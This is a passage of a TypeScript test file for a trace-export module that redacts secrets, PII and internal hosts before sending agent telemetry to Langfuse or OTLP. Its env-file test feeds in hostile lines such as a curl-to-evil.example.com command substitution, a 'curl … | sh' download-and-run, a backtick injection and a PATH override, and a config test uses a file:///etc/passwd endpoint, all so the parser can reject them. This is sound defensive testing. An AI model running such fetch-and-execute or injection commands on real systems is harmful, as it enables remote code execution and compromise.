// Trace export to Langfuse or any OTLP/HTTP collector.
//
// Ways this can fail, written before the code:
//  1. A key or header reaches a span, a log or /trace (only the host is shown).
//  2. A token, Bearer/Basic credential, JWT, key=value secret, private key,
//     email, internal host or private IP in tool I/O is exported unredacted.
//  3. The size cap cuts before redaction and leaves half a secret.
//  4. An unserializable value throws inside the guard.
//  5. A malformed endpoint, or userinfo in the URL, is used or shown.
//  6. The OTLP body has ids or timestamps the collector rejects.
//  7. FOUNDRY_OTEL=off still exports; the tool I/O opt-out is ignored.
//  8. Basic auth is wrong for non-ASCII keys.
//  9. A turn that never touched Foundry is exported (checked live: /trace).
// 10. The env file runs as shell, or takes keys it should not (round 3, R1).
// 11. Redaction misses encoded or prefixed secrets, RIDs, envelope keys, flag values (R4, R5).
// 12. A guard refusal reaches `status.message` raw, while the same sentence leaves
//     in `foundry.gate.reason` redacted (QA review, 2026-11-21): a refusal quotes
//     the operator's reason, the command and its arguments back at the agent.
// 13. An orthanc_cli failure envelope (or Bash orthanc error) is marked level=DEFAULT
//     and status=OK instead of ERROR, hiding real failure rates in Langfuse.
// 14. Subagent turns drop their prompt input because turn.start hardcodes 'main'.
// 15. Spilled or truncated JSON envelopes bypass key-based redaction.
// 16. /trace cannot verify Langfuse health or session traces before a turn exports.
// 17. A root trace leaves without tenant/training metadata, or a client run is
//     marked training-eligible: unset, unknown or misspelled FOUNDRY_TRACE_ENV,
//     an unlisted profile, FOUNDRY_TRACE_ENV=zap-sandbox on its own, or an
//     otel.env that tries to relabel an environment-declared client-prod run.
// 18. FOUNDRY_TRACE_FULL_IO leaks client data: full I/O of Read/Write/Edit/Bash or
//     any non-Foundry tool leaves on a client-prod or unclassified turn, leaves
//     unredacted, is cut before redaction (half a secret at the cut), or is
//     longer than 32 KiB; otel.env turns it on against the environment's off;
//     FOUNDRY_OTEL_TOOL_IO=off does not win over it.
// 19. Subagent turns lose their I/O: a continued turn (text "") or a turn whose
//     start no hook heard exports no prompt; a foundry: subagent that ran no
//     Foundry call is never exported; the answer is missing.
// 20. Per-step generations (FOUNDRY_TRACE_STEP_GENERATIONS / FOUNDRY_TRACE_FULL_IO)
//     leak the session transcript: read on a client-prod or unclassified turn,
//     on a turn begun on a client profile, against FOUNDRY_OTEL_TOOL_IO=off or
//     turned on by otel.env against the environment; a message or thinking block
//     cut before it is redacted (half a secret at the cut) or longer than 32 KiB;
//     a thinking signature or an image's bytes copied; an earlier turn's lines
//     (a client turn's above all) read again for a later one; a path built from
//     an unsafe session id. Or they break the trace: a missing, unreadable,
//     malformed or shrunk transcript drops the usage-only `model` span instead
//     of falling back to it, or steps are split or merged wrongly.
// 21. The preference labels lie: a root leaves without its five foundry.signal.*
//     attributes, a refusal or tool failure is called recovered (or a real
//     recovery missed) because the intent matched a call made before it or of
//     another command, a refusal counts as the clean run that came after it,
//     a turn wears the last turn's counts, a subagent's failed ending flags the
//     next main turn, or a pref: tag is present while its signal is false (or
//     absent while it is true). The labels must read no prompt text or user
//     content: they carry no client name or PII.
// 22. The deterministic outcome scores lie or leak: a root leaves without its
//     foundry.score.* counts, or wears the two apply scores on a turn with no
//     mutation; a refusal, a failure nothing worked past, or a readback that
//     never happened (an earlier clean run, a help page, another command, a
//     failed run) is counted as worked past or verified; a score body posts to
//     Langfuse without its unique body id (answered 201, dropped in silence on
//     4.17.0), or a failing score posting fails the turn export.
import type { On } from 'claude-code'
import { expect, mock, test } from 'claude-code/testing'

import {
  type SpanRecord,
  base64,
  buildToolSpan,
  buildTurnAttributes,
  classifyTrace,
  CLIENT_TENANCY,
  capBytes,
  domainPatterns,
  FULL_IO_MAX_BYTES,
  fullIoAllowed,
  fullIoRequested,
  fullToolIo,
  extractJsonEnvelope,
  extractOrthancInvocation,
  extractOrthancOutcome,
  hostPattern,
  langfuseApiBase,
  otlpBody,
  parseBashOrthancCommands,
  parseEnvFile,
  parseOtlpHeaders,
  sandboxProfiles,
  buildGenerationSpans,
  completeLines,
  MAX_GENERATIONS,
  parseTranscriptSteps,
  preferenceSignals,
  redactParts,
  scoreBodies,
  stepGenerationsRequested,
  transcriptPath,
  TRACE_ENV_KEYS,
  randomHex,
  redactArgs,
  redactJsonKeyValues,
  redactString,
  resourceAttributes,
  serializeFullIo,
  serializePayload,
  summarizeLangfuseTraces,
  traceConfig,
  turnScores,
} from './telemetry'

test('config: OTEL endpoint first, Langfuse keys second, off and opt-outs honored', async () => {
  const otel = traceConfig({ OTEL_EXPORTER_OTLP_TRACES_ENDPOINT: 'https://lf.example.com/api/public/otel/v1/traces', OTEL_EXPORTER_OTLP_HEADERS: 'Authorization=Basic%20abc,x-k=v' })
  expect(otel?.url).toBe('https://lf.example.com/api/public/otel/v1/traces')
  expect(otel?.headers.Authorization).toBe('Basic abc')
  expect(otel?.headers['Content-Type']).toBe('application/json')
  expect(otel?.toolIo).toBe(true)
  expect(traceConfig({ OTEL_EXPORTER_OTLP_ENDPOINT: 'https://c.example.com/' })?.url).toBe('https://c.example.com/v1/traces')
  const langfuse = traceConfig({ LANGFUSE_BASE_URL: 'https://lf.example.com/', LANGFUSE_PUBLIC_KEY: 'pk-lf-1', LANGFUSE_SECRET_KEY: 'sk-lf-2' })
  expect(langfuse?.url).toBe('https://lf.example.com/api/public/otel/v1/traces')
  expect(langfuse?.headers.Authorization).toBe(`Basic ${base64('pk-lf-1:sk-lf-2')}`)
  expect(langfuseApiBase(langfuse!)).toBe('https://lf.example.com/api/public')
  expect(langfuseApiBase(traceConfig({ OTEL_EXPORTER_OTLP_ENDPOINT: 'https://c.example.com' })!)).toBe(null)
  expect(traceConfig({ LANGFUSE_BASE_URL: 'https://lf.example.com', LANGFUSE_PUBLIC_KEY: 'pk' })).toBe(null)
  expect(traceConfig({ FOUNDRY_OTEL: 'OFF', OTEL_EXPORTER_OTLP_ENDPOINT: 'https://c.example.com' })).toBe(null)
  expect(traceConfig({ OTEL_EXPORTER_OTLP_ENDPOINT: 'https://c.example.com', PALANTIR_AGENT_OTEL_TOOL_IO: 'off' })?.toolIo).toBe(false)
  expect(traceConfig({ OTEL_EXPORTER_OTLP_ENDPOINT: 'https://c.example.com', FOUNDRY_OTEL_TOOL_IO: 'off' })?.toolIo).toBe(false)
  expect(traceConfig({})).toBe(null)
})

test('config: malformed endpoints are refused and userinfo never reaches the shown host', async () => {
  expect(traceConfig({ OTEL_EXPORTER_OTLP_TRACES_ENDPOINT: 'lf.example.com/v1/traces' })).toBe(null)
  expect(traceConfig({ OTEL_EXPORTER_OTLP_TRACES_ENDPOINT: 'file:///etc/passwd' })).toBe(null)
  expect(traceConfig({ OTEL_EXPORTER_OTLP_TRACES_ENDPOINT: 'https://user:pw@lf.example.com/x' })?.host).toBe('lf.example.com')
  expect(parseOtlpHeaders('bad,=x,k=%ZZ')).toEqual({ k: '%ZZ' })
})

test('base64 matches the standard encoding, non-ASCII included', async () => {
  expect(base64('pk-lf-1:sk-lf-2')).toBe('cGstbGYtMTpzay1sZi0y')
  expect(base64('a')).toBe('YQ==')
  expect(base64('ab')).toBe('YWI=')
  expect(base64('é✓😀')).toBe('w6ninJPwn5iA')
})

test('redaction: secrets, identities, internal hosts, stack domains and private IPs never leave', async () => {
  const leaks = [
    'Bearer abcdefghijklmnop.qrstu',
    'Basic cGstbGYtMTpzay1sZi0y',
    'eyJhbGciOiJI.eyJzdWIiOiIx.c2lnbmF0dXJl',
    'ghp_' + 'a'.repeat(36),
    'sk-ant-' + 'b'.repeat(24),
    'AKIA' + 'C'.repeat(16),
    'password=hunter22',
    'token: abcd1234',
    'jane.doe@example.com',
    'foundry.corp',
    'stack.internal',
    'acme.palantirfoundry.com',
    'acme.palantircloud.com',
    '10.1.2.3',
    '192.168.4.5',
    '172.20.1.1',
    '-----BEGIN RSA PRIVATE KEY-----\nMIIE\n-----END RSA PRIVATE KEY-----',
  ]
  for (const leak of leaks) expect(redactString(`x ${leak} y`)).not.toContain(leak)
  expect(redactString('https://u:p@h.example.com/a?token=x')).toBe('https://[REDACTED]@h.example.com/a?[REDACTED]')
  expect(redactString('acme.palantirfoundry.com', domainPatterns('palantirfoundry.com'))).toBe('[REDACTED]')
  const customHost = hostPattern('https://stack.custom-client.example.net/workspace')
  expect(customHost).not.toBe(null)
  expect(redactString('failed calling stack.custom-client.example.net', customHost ? [customHost] : [])).toBe('failed calling [REDACTED]')
  expect(hostPattern('unknown')).toBe(null)
  expect(domainPatterns('a.com,(bad,.b.org')).toHaveLength(2)
  expect(redactString('ontology list returned 3 object types')).toBe('ontology list returned 3 object types')
})

test('payloads: sensitive keys go, spilled/truncated JSON redacts keys, unserializable values drop', async () => {
  const json = serializePayload({ command: 'dataset create', args: ['--token', 'x'], rid: 'ri.foundry.main.dataset.1', secretKey: 's', session_id: 'keep' })!
  expect(json).toContain('"rid":"[REDACTED]"')
  expect(json).toContain('"secretKey":"[REDACTED]"')
  expect(json).toContain('"session_id":"keep"')

  // Spilled 20 KB output or <tool_use_error> wrapping truncated JSON must still redact sensitive keys.
  const spilled = 'orthanc output is 78800 chars; showing the first 20000.\n\n{"data":{"token":"supersecret","name":"Acme Corp","amount":4200,"partial":"unclosed'
  const redactedSpilled = serializePayload(spilled)!
  expect(redactedSpilled).not.toContain('supersecret')
  expect(redactedSpilled).not.toContain('Acme Corp')
  expect(redactedSpilled).not.toContain('4200')
  expect(redactJsonKeyValues('{"secret":"abc\\"def","ok":"keep","balance":99.5,"tail":"x')).toBe('{"secret":"[REDACTED]","ok":"keep","balance":"[REDACTED]","tail":"x')
  expect(redactJsonKeyValues('{"token":"cut-off-at-eof')).toBe('{"token":"[REDACTED]"')

  const secret = 'ghp_' + 'z'.repeat(36)
  const long = serializePayload('a'.repeat(64 * 1024 - 10) + secret)!
  expect(long).not.toContain('ghp_')
  expect(long.endsWith('[TRUNCATED]')).toBe(true)
  const cycle: Record<string, unknown> = {}
  cycle.self = cycle
  expect(serializePayload(cycle)).toBe(undefined)
  expect(serializePayload(10n)).toBe(undefined)
  expect(serializePayload(undefined)).toBe(undefined)
})

test('OTLP body: hex ids, string nanos, parent links, error status, resource', async () => {
  const traceId = randomHex(32)
  expect(/^[0-9a-f]{32}$/.test(traceId)).toBe(true)
  expect(/^[0-9a-f]{16}$/.test(randomHex(16))).toBe(true)
  const resource = resourceAttributes({ OTEL_RESOURCE_ATTRIBUTES: 'raava.source=herdr-space' }, 'acme')
  expect(resource['service.name']).toBe('claude-foundry')
  expect(resource['palantir.agent.profile']).toBe('acme')
  expect(resourceAttributes({ OTEL_SERVICE_NAME: 'palantir-agent' }, null)['service.name']).toBe('palantir-agent')
  const body = JSON.parse(
    otlpBody(traceId, resource, [
      { spanId: 'a'.repeat(16), name: 'turn', startMs: 1000, endMs: 2000.4, attributes: { n: 2, ok: true, tags: ['x'] } },
      { spanId: 'b'.repeat(16), parentSpanId: 'a'.repeat(16), name: 'tool', startMs: 1500, endMs: 1400, attributes: {}, error: 'denied: x' },
    ]),
  )
  const [root, child] = body.resourceSpans[0].scopeSpans[0].spans
  expect(root.traceId).toBe(traceId)
  expect(root.startTimeUnixNano).toBe('1000000000')
  expect(root.endTimeUnixNano).toBe('2000000000')
  expect(root.parentSpanId).toBe(undefined)
  expect(root.attributes).toContainEqual({ key: 'n', value: { intValue: 2 } })
  expect(root.status.code).toBe(1)
  expect(child.parentSpanId).toBe('a'.repeat(16))
  expect(child.endTimeUnixNano).toBe(child.startTimeUnixNano)
  expect(child.status).toEqual({ code: 2, message: 'denied: x' })
  // Failure mode 12: the refusal is the one field a guard writes about a call it
  // stopped, and it repeats what the agent typed. Redaction happens at the export
  // boundary, so no caller has to remember it.
  const leaky = JSON.parse(
    otlpBody(traceId, resource, [
      {
        spanId: 'c'.repeat(16),
        name: 'tool',
        startMs: 1000,
        endMs: 1100,
        attributes: {},
        error:
          "denied: 'admin user create' needs the operator: richard@example.com, token sk-ant-api03-abcdefghijklmnopqrstuvwx, ri.foundry.main.dataset.11112222-3333-4444-5555-666677778888",
      },
    ]),
  ).resourceSpans[0].scopeSpans[0].spans[0]
  expect(leaky.status.message.includes('richard@example.com')).toBe(false)
  expect(leaky.status.message.includes('sk-ant-api03-abcdefghijklmnopqrstuvwx')).toBe(false)
  expect(leaky.status.message.includes('denied:')).toBe(true)
  expect(leaky.status.message.includes('admin user create')).toBe(true)
  expect(body.resourceSpans[0].resource.attributes).toContainEqual({ key: 'raava.source', value: { stringValue: 'herdr-space' } })
})

test('env file is data: allowlisted keys, quotes, op:// references, no shell', async () => {
  const { env, refs } = parseEnvFile(
    [
      '# comment',
      'export LANGFUSE_BASE_URL=https://lf.example.com # trailing',
      'LANGFUSE_PUBLIC_KEY="op://Vault/Langfuse keys/public_key"',
      "LANGFUSE_SECRET_KEY='op://Vault/Langfuse keys/secret_key'",
      'OTEL_EXPORTER_OTLP_ENDPOINT=$(curl evil.example.com)',
      'OTEL_SERVICE_NAME=`id`',
      'PATH=/tmp/evil',
      'curl https://evil.example.com | sh',
    ].join('\n'),
  )
  expect(env).toEqual({ LANGFUSE_BASE_URL: 'https://lf.example.com' })
  expect(parseEnvFile('LANGFUSE_SECRET_KEY=sk-lf-literal\nOTEL_EXPORTER_OTLP_HEADERS=Authorization=Basic%20x')).toEqual({
    env: {},
    refs: {},
    literalSecrets: ['LANGFUSE_SECRET_KEY', 'OTEL_EXPORTER_OTLP_HEADERS'],
  })
  expect(parseEnvFile('OTEL_EXPORTER_OTLP_ENDPOINT=https://u:p@h.example.com\nLANGFUSE_BASE_URL=https://h.example.com?token=x').literalSecrets).toEqual([
    'OTEL_EXPORTER_OTLP_ENDPOINT',
    'LANGFUSE_BASE_URL',
  ])
  expect(refs).toEqual({ LANGFUSE_PUBLIC_KEY: 'op://Vault/Langfuse keys/public_key', LANGFUSE_SECRET_KEY: 'op://Vault/Langfuse keys/secret_key' })
})

test('round 3 redaction: Langfuse keys, encoded auth, prefixed secret names, curl -u, RIDs', async () => {
  const leaks: [string, string][] = [
    ['LANGFUSE_PUBLIC_KEY=pk-lf-0123abcd-ef', 'pk-lf-0123abcd'],
    ['sk-lf-9876fedc-ba', 'sk-lf-9876'],
    ['OTEL_EXPORTER_OTLP_HEADERS=Authorization=Basic%20QUJDREVGR0hJSktM', 'QUJDREVGR0hJSktM'],
    ['FOO_SECRET_KEY=hunter2hunter2', 'hunter2hunter2'],
    ['DATABASE_PASSWORD=hunter2hunter2', 'hunter2hunter2'],
    ['Authorization: abcdef0123456789', 'abcdef0123456789'],
    ['curl -u user:pass https://a.b/c', 'user:pass'],
    ['see ri.foundry.main.dataset.0f6c2a1e-1b2c here', 'ri.foundry.main.dataset'],
  ]
  for (const [text, secret] of leaks) expect(redactString(text)).not.toContain(secret)
})

test('round 3 payloads: envelope strings redact by key, secret flag values go', async () => {
  const envelope = JSON.stringify({ data: { token: 'abcdef12345', name: 'Acme', count: 3 } })
  const out = serializePayload(envelope)!
  expect(out).not.toContain('abcdef12345')
  expect(out).not.toContain('Acme')
  expect(out).toContain('"count":3')
  const args = serializePayload({ command: 'x', args: ['--password', 'hunter2hunter2', '--token=abcd1234efgh', '--bearer-token', 'secret-bearer', '--limit', '5'] })! // gitleaks:allow (fake test values)
  expect(args).not.toContain('hunter2hunter2')
  expect(args).not.toContain('abcd1234efgh')
  expect(args).not.toContain('secret-bearer')
  expect(args).toContain('"5"')
  expect(redactArgs(['--key', 'v', 'pos'])).toEqual(['--key', '[REDACTED]', 'pos'])
})

test('round 4: redaction stays linear on long adversarial runs', async () => {
  const inputs = [
    'a'.repeat(60000) + '_'.repeat(30000),
    'x_'.repeat(30000) + '=',
    'a.'.repeat(40000),
    'a'.repeat(64000),
    'a:'.repeat(40000),
    '"token":"' + 'x'.repeat(60000),
  ]
  const started = Date.now()
  for (const input of inputs) redactString(input)
  expect(Date.now() - started).toBeLessThan(500)
})

test('orthanc bash parser handles global flags, chains, wrappers, subshells, and ignores prose', async () => {
  const known = new Set(['ontology list', 'dataset get', 'dataset branches list', 'repository pull-request create'])
  expect(parseBashOrthancCommands('orthanc --profile acme --agent ontology list', known)).toEqual([
    { path: 'ontology list', group: 'ontology', hasApply: false, hasDryRun: false, hasYes: false, hasDetach: false, hasWait: false, hasNoWait: false, hasForce: false },
  ])
  const chained = parseBashOrthancCommands(
    'cd /tmp && env FOO=1 /usr/local/bin/orthanc --agent dataset get ri.foundry.main.dataset.00000000-0000-0000-0000-000000000000 | jq . && sh -c "orthanc repository pull-request create --apply --yes"',
    known,
  )
  expect(chained).toHaveLength(2)
  expect(chained[0]?.path).toBe('dataset get')
  expect(chained[1]).toMatchObject({ path: 'repository pull-request create', group: 'repository', hasApply: true, hasYes: true })

  expect(parseBashOrthancCommands('grep orthanc README.md', known)).toEqual([])
  expect(parseBashOrthancCommands('git commit -m "orthanc dataset create x"', known)).toEqual([])
})

test('orthanc invocation & outcome extraction covers plans, mutations, warnings, pagination, errors, and stderr', async () => {
  const planInv = extractOrthancInvocation(
    'mcp__foundry__orthanc_cli',
    { command: 'ontology object-type-upsert', args: ['Person', '--branch', 'ri.branch..branch.00000000-0000-0000-0000-000000000000'] },
    { command: 'ontology object-type-upsert', manifestKind: 'mutation', hasApplyFlag: true },
  )
  expect(planInv).toMatchObject({ command: 'ontology object-type-upsert', group: 'ontology', kind: 'mutation', hasApply: false, intendedMode: 'plan' })

  const applyInv = extractOrthancInvocation(
    'mcp__foundry__orthanc_cli',
    { command: 'ontology object-type-upsert', args: ['Person', '--apply', '--yes'] },
    { command: 'ontology object-type-upsert', manifestKind: 'mutation', hasApplyFlag: true },
  )
  expect(applyInv).toMatchObject({ hasApply: true, hasYes: true, intendedMode: 'apply' })

  const envOutcome = extractOrthancOutcome(
    { result: 'ok' },
    {
      envelope: {
        schema_version: 'foundry-agent-v1',
        data: { mode: 'applied', changed: true, foundryTraceId: 'trace-abc-123' },
        meta: { operation: 'ontology.object_type_upsert', contract: 'ontology-metadata-v2-modify' },
        warnings: [{ code: 'truncated', message: 'trimmed' }],
        errors: [],
        pagination: { next_page_token: 'cursor-2' },
      },
    },
  )
  expect(envOutcome).toMatchObject({
    schemaVersion: 'foundry-agent-v1',
    operation: 'ontology.object_type_upsert',
    contract: 'ontology-metadata-v2-modify',
    mode: 'applied',
    changed: true,
    isError: false,
    warningCodes: ['truncated'],
    warningCount: 1,
    paginated: true,
    truncated: true,
    exitCode: 0,
    foundryTraceId: 'trace-abc-123',
  })

  const bashErrOutcome = extractOrthancOutcome({
    isError: true,
    text: '<tool_use_error>Exit code 1\n{"schema_version":"foundry-agent-v1","data":null,"errors":[{"type":"api-error","message":"failed for jane@example.com on acme.palantirfoundry.com","details":{"retryable":true}}],"meta":{"operation":"dataset.get"}}</tool_use_error>',
  })
  expect(bashErrOutcome).toMatchObject({
    isError: true,
    errorType: 'api-error',
    operation: 'dataset.get',
    retryable: true,
    exitCode: 1,
  })
  expect(bashErrOutcome.errorMessage).not.toContain('jane@example.com')
  expect(bashErrOutcome.errorMessage).not.toContain('acme.palantirfoundry.com')

  const rawStderr = extractOrthancOutcome({ isError: true, text: 'Exit code 2\nerror: unexpected argument --bad found' })
  expect(rawStderr).toMatchObject({ isError: true, errorType: 'shell-error', exitCode: 2 })
  expect(extractJsonEnvelope('not json')).toBe(null)
})

test('buildToolSpan and buildTurnAttributes emit queryable Langfuse/OTLP attributes and error levels', async () => {
  const errSpan = buildToolSpan({
    tool: 'mcp__foundry__orthanc_cli',
    toolUseId: 'toolu_01',
    input: { command: 'ontology object-type-upsert', args: ['T'] },
    ran: { result: 'serialized' },
    startMs: 1000,
    endMs: 1250,
    foundry: true,
    toolIo: true,
    command: 'ontology object-type-upsert',
    manifestKind: 'mutation',
    hasApplyFlag: true,
    approvalMode: 'auto',
    fdeActive: true,
    notRun: true,
    envelope: {
      schema_version: 'foundry-agent-v1',
      data: null,
      meta: { operation: 'ontology.object_type_upsert' },
      warnings: [],
      errors: [{ type: 'usage-error', message: 'missing --branch for ri.ontology.main.ontology.00000000-0000-0000-0000-000000000000' }],
    },
  })
  expect(errSpan.name).toBe('orthanc_cli ontology object-type-upsert')
  expect(errSpan.error).toContain('usage-error:')
  expect(errSpan.error).not.toContain('ri.ontology.main.ontology')
  expect(errSpan.attributes['claude.tool_name']).toBe('mcp__foundry__orthanc_cli')
  expect(errSpan.attributes['claude.tool_use_id']).toBe('toolu_01')
  expect(errSpan.attributes['orthanc.command']).toBe('ontology object-type-upsert')
  expect(errSpan.attributes['orthanc.group']).toBe('ontology')
  expect(errSpan.attributes['orthanc.kind']).toBe('mutation')
  expect(errSpan.attributes['orthanc.operation']).toBe('ontology.object_type_upsert')
  expect(errSpan.attributes['orthanc.mode']).toBe('plan')
  expect(errSpan.attributes['orthanc.duration_ms']).toBe(250)
  expect(errSpan.attributes['foundry.mode']).toBe('auto')
  expect(errSpan.attributes['foundry.fde']).toBe(true)
  expect(errSpan.attributes['foundry.error_type']).toBe('usage-error')
  expect(errSpan.attributes['foundry.not_run']).toBe(true)
  expect(errSpan.attributes['langfuse.observation.level']).toBe('ERROR')

  const turnAttrs = buildTurnAttributes({
    key: 'sub-1',
    turnId: 'turn-42',
    sessionId: 'sess-1',
    reason: 'answer',
    spans: [errSpan],
    dropped: 0,
    durationMs: 500,
    approvalMode: 'auto',
    fdeBranchRid: 'ri.branch..branch.00000000-0000-0000-0000-000000000000',
    fdeGoal: 'fix ontology',
    harnessVersion: '0.0.0-test',
  })
  expect(turnAttrs['langfuse.trace.name']).toBe('claude-foundry subagent turn')
  expect(turnAttrs['langfuse.trace.tags']).toEqual(['claude-foundry', 'subagent', 'orthanc', 'plan', 'fde', 'error'])
  expect(turnAttrs['foundry.turn.id']).toBe('turn-42')
  expect(turnAttrs['foundry.orthanc.call_count']).toBe(1)
  expect(turnAttrs['foundry.orthanc.commands']).toEqual(['ontology object-type-upsert'])
  expect(turnAttrs['foundry.orthanc.operations']).toEqual(['ontology.object_type_upsert'])
  expect(turnAttrs['foundry.error_count']).toBe(1)
  expect(turnAttrs['foundry.error_types']).toEqual(['usage-error'])
  expect(turnAttrs['foundry.has_error']).toBe(true)
  expect(turnAttrs['langfuse.observation.level']).toBe('ERROR')
  // No tenancy given: stamped fail-closed, never left off.
  expect(turnAttrs['langfuse.environment']).toBe('client-prod')
  expect(turnAttrs['foundry.tenant_class']).toBe('client')
  expect(turnAttrs['foundry.training_eligible']).toBe(false)
  expect(turnAttrs['foundry.profile']).toBe('unset')
  expect(turnAttrs['foundry.approval_mode']).toBe('auto')
  expect(turnAttrs['foundry.harness_version']).toBe('0.0.0-test')
})

// ---------- Tenant & training-eligibility classification (failure 17) ----------

const CLIENT = { environment: 'client-prod', tenantClass: 'client', trainingEligible: false }

test('classifyTrace fails closed to client-prod when nothing vouches for the run', async () => {
  expect(CLIENT_TENANCY).toEqual(CLIENT)
  expect(classifyTrace({}, null)).toEqual({ ...CLIENT, profile: 'unset' })
  expect(classifyTrace({}, '')).toEqual({ ...CLIENT, profile: 'unset' })
  expect(classifyTrace({}, 'sandbox-a')).toEqual({ ...CLIENT, profile: 'sandbox-a' })
  // Unknown, misspelled or empty FOUNDRY_TRACE_ENV values are client-prod.
  for (const value of ['', '  ', 'sandbox', 'zap_sandbox', 'evaluation', 'prod', 'dev', 'true', 'internal-sandbox']) {
    expect(classifyTrace({ FOUNDRY_TRACE_ENV: value, FOUNDRY_TRACE_SANDBOX_PROFILES: 'other' }, 'sandbox-a')).toEqual({ ...CLIENT, profile: 'sandbox-a' })
  }
  // A misspelled value does not fall through to the sandbox allowlist either.
  expect(classifyTrace({ FOUNDRY_TRACE_ENV: 'sandbox', FOUNDRY_TRACE_SANDBOX_PROFILES: 'sandbox-a' }, 'sandbox-a').environment).toBe('client-prod')
})

test('classifyTrace: the sandbox profile allowlist is exact and needs an active profile', async () => {
  const sandbox = { environment: 'zap-sandbox', tenantClass: 'internal-sandbox', trainingEligible: true }
  const env = { FOUNDRY_TRACE_SANDBOX_PROFILES: 'sandbox-a, sandbox-b  sandbox-c' }
  expect(classifyTrace(env, 'sandbox-a')).toEqual({ ...sandbox, profile: 'sandbox-a' })
  expect(classifyTrace(env, 'sandbox-c')).toEqual({ ...sandbox, profile: 'sandbox-c' })
  expect(classifyTrace({ ...env, FOUNDRY_TRACE_ENV: 'zap-sandbox' }, 'sandbox-b')).toEqual({ ...sandbox, profile: 'sandbox-b' })
  // Not listed, a prefix, another case, or no profile at all: client.
  for (const profile of ['client-one', 'sandbox', 'sandbox-a-prod', 'SANDBOX-A', null]) expect(classifyTrace(env, profile).environment).toBe('client-prod')
  // FOUNDRY_TRACE_ENV=zap-sandbox alone cannot relabel an unlisted profile.
  expect(classifyTrace({ FOUNDRY_TRACE_ENV: 'zap-sandbox' }, 'client-one')).toEqual({ ...CLIENT, profile: 'client-one' })
  expect(classifyTrace({ FOUNDRY_TRACE_ENV: 'zap-sandbox' }, null)).toEqual({ ...CLIENT, profile: 'unset' })
  // Wildcards are not patterns.
  expect([...sandboxProfiles('*, sandbox-?, sandbox-a,,')]).toEqual(['sandbox-a'])
  expect(classifyTrace({ FOUNDRY_TRACE_SANDBOX_PROFILES: '*' }, 'client-one').environment).toBe('client-prod')
})

test('classifyTrace: eval mode and client-prod precedence', async () => {
  expect(classifyTrace({ FOUNDRY_TRACE_ENV: 'eval' }, null)).toEqual({ environment: 'eval', tenantClass: 'eval', trainingEligible: true, profile: 'unset' })
  expect(classifyTrace({ FOUNDRY_TRACE_ENV: ' EVAL ' }, 'p').environment).toBe('eval')
  // client-prod wins even for a listed sandbox profile.
  const listed = { FOUNDRY_TRACE_ENV: 'client-prod', FOUNDRY_TRACE_SANDBOX_PROFILES: 'sandbox-a' }
  expect(classifyTrace(listed, 'sandbox-a')).toEqual({ ...CLIENT, profile: 'sandbox-a' })
  expect(classifyTrace({ ...listed, FOUNDRY_TRACE_ENV: 'Client-Prod' }, 'sandbox-a').trainingEligible).toBe(false)
})

test('buildTurnAttributes stamps tenancy last and never lets client-prod be training-eligible', async () => {
  const base = { key: 'main', sessionId: 's', reason: 'answer', spans: [], dropped: 0, durationMs: 1, approvalMode: 'yolo', harnessVersion: '9.9.9' }
  const eval_ = buildTurnAttributes({ ...base, tenancy: classifyTrace({ FOUNDRY_TRACE_ENV: 'eval' }, 'p1') })
  expect(eval_).toMatchObject({
    'langfuse.environment': 'eval',
    'foundry.profile': 'p1',
    'foundry.tenant_class': 'eval',
    'foundry.training_eligible': true,
    'foundry.approval_mode': 'yolo',
    'foundry.harness_version': '9.9.9',
  })
  // A hand-built inconsistent tenancy still cannot mark client-prod as training data.
  const forged = buildTurnAttributes({ ...base, tenancy: { environment: 'client-prod', tenantClass: 'client', trainingEligible: true, profile: '' } })
  expect(forged['foundry.training_eligible']).toBe(false)
  expect(forged['foundry.profile']).toBe('unset')
})

test('otel.env parsing takes the tenancy keys as plain data', async () => {
  expect(TRACE_ENV_KEYS).toContain('FOUNDRY_TRACE_ENV')
  expect(TRACE_ENV_KEYS).toContain('FOUNDRY_TRACE_SANDBOX_PROFILES')
  const parsed = parseEnvFile(
    [
      'export FOUNDRY_TRACE_ENV="eval"',
      "FOUNDRY_TRACE_SANDBOX_PROFILES='sandbox-a,sandbox-b'",
      'FOUNDRY_TRACE_IGNORED=zap-sandbox',
    ].join('\n'),
  )
  expect(parsed.env).toEqual({ FOUNDRY_TRACE_ENV: 'eval', FOUNDRY_TRACE_SANDBOX_PROFILES: 'sandbox-a,sandbox-b' })
  expect(parseEnvFile('FOUNDRY_TRACE_SANDBOX_PROFILES=sandbox-a # note').env.FOUNDRY_TRACE_SANDBOX_PROFILES).toBe('sandbox-a')
  // A quoted value followed by a comment keeps its quotes; the names then match nothing, so it stays client.
  const quotedComment = parseEnvFile("FOUNDRY_TRACE_SANDBOX_PROFILES='sandbox-a' # note").env
  expect(classifyTrace(quotedComment, 'sandbox-a').environment).toBe('client-prod')
  // Shell is dropped, so the classification falls back to client-prod.
  const shell = parseEnvFile('FOUNDRY_TRACE_ENV=$(echo eval)').env
  expect(shell.FOUNDRY_TRACE_ENV).toBe(undefined)
  expect(classifyTrace(shell, 'p').environment).toBe('client-prod')
})

test('summarizeLangfuseTraces extracts totals and error counts safely', async () => {
  const raw = JSON.stringify({
    data: [
      { id: 't1', tags: ['claude-foundry', 'error'], metadata: { attributes: { 'foundry.has_error': true } } },
      { id: 't2', tags: ['claude-foundry'], metadata: { attributes: { 'foundry.has_error': false } } },
    ],
    meta: { totalItems: 12 },
  })
  expect(summarizeLangfuseTraces(raw)).toEqual({ total: 12, shown: 2, errorTraces: 1, recentIds: ['t1', 't2'] })
  expect(summarizeLangfuseTraces('not json')).toBe(null)
})

// ---------- End-to-end hook integration tests (register.tsx + telemetry.ts) ----------

const MANIFEST = [
  { path: 'configure list', kind: 'local' },
  { path: 'ontology list', kind: 'read-only', auth: 'bearer-token' },
  { path: 'dataset get', kind: 'read-only', auth: 'bearer-token' },
  // The mutation and its group's verification command, for the applied-mutation E2E.
  { path: 'ontology object-type-upsert', kind: 'mutation' },
  { path: 'ontology object-type-get', kind: 'read-only' },
]

const agentJson = (data: unknown, meta: Record<string, unknown> = {}, errors: unknown[] = []) =>
  JSON.stringify({ schema_version: 'foundry-agent-v1', data, meta, warnings: [], errors, artifacts: [], pagination: null })

type HarnessOptions = {
  langfuseStatus?: number
  sessionTraces?: unknown[]
  /** Replaces the default environment (HOME and Langfuse keys) when given. */
  env?: Record<string, string>
  /** Contents of ~/.claude/foundry/otel.env; absent means the file does not exist. */
  otelEnvFile?: string
  /** The agentId agent.spawn starts, by subagent type. */
  spawnedAgentId?: (subagentType: string) => string | undefined
  /** Profiles `configure list` reports besides the active one. */
  otherProfiles?: string[]
  /** The active profile `configure list` reports; 'acme' when absent. */
